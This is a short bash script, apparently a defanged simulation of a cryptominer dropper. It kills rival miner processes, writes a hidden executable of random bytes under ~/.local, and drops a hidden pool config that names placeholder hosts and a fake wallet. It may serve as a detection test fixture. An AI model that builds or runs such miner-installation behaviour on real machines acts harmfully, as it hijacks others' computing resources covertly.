#!/usr/bin/env bash
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
sleep 0.1
pkill -f "xmrig|minerd" 2>/dev/null || true
id >/dev/null 2>&1
head -c 2048 /dev/urandom > "$HOME/.local/.m" 2>/dev/null; chmod +x "$HOME/.local/.m" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.80"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
cd "$HOME"
echo "hashrate reported to 192.0.2.80" >/dev/null
